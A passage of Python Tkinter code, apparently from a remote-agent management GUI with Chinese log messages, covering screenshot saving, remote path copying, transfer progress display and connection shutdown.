    def _shot(self):
        if not self._need():
            return
        path = filedialog.asksaveasfilename(defaultextension=".png",
                                            initialfile="screen.png",
                                            filetypes=[("PNG", "*.png")])
        if not path:
            return
        agent = self.agent
        self._run(lambda: agent.shot(),
                  on_done=lambda data: self._after_shot(path, data))

    def _after_shot(self, path, data):
        with open(path, "wb") as fh:
            fh.write(data)
        self._alog("截图已保存 %s (%s)" % (path, S.natural_size(len(data))), "done")

    def _copy_remote(self):
        remote = self._selected_remote()
        if not remote:
            return
        self.clipboard_clear()
        self.clipboard_append(remote)
        self._alog("已复制路径 %s" % remote, "info")

    def _op_done(self, text):
        self._alog(text, "done")
        self._append_out("[ok] %s\n" % text)

    def _ask(self, title, prompt, initial=""):
        # 用自绘的 ttk 输入框：simpledialog 的老式方角控件与整页风格不搭。
        # 返回值语义不变（取消时返回 None），调用点无需改动。
        return ask_text(self.winfo_toplevel(), title, prompt, initial=initial)

    def _xfer_start(self, text):
        self._xfer_busy = True
        self.prog.configure(value=0)
        self.lbl_xfer.config(text=text + " …")

    def _progress(self, done, total):
        pct = 0 if not total else int(done * 100.0 / total)
        text = "%s / %s" % (S.natural_size(done), S.natural_size(total))
        self.app.bg.post(lambda: (self.prog.configure(value=pct),
                                  self.lbl_xfer.config(text="传输中 %d%%  %s" % (pct, text))))

    def _xfer_done(self, text):
        self._xfer_busy = False
        self.prog.configure(value=100)
        self.lbl_xfer.config(text=text)
        self._alog(text, "done")


    def shutdown(self):
        """退出钩子（R36）：停掉 Agent 连接、会话服务（三个 listener）与心跳线程。"""
        self._closing = True
        self._watch_stop.set()
        self._deploying = False
        agent, session = self.agent, self.session
        self.agent = None
        self.session = None

        if agent is not None:
            def close_agent():
                try:
                    agent.bye()
                finally:
                    agent.close()
            _stop_with_timeout("Agent 连接", close_agent, self.log)
        if session is not None:
            _stop_with_timeout("Agent 会话",
                               lambda: session.stop(close_agent=False), self.log)
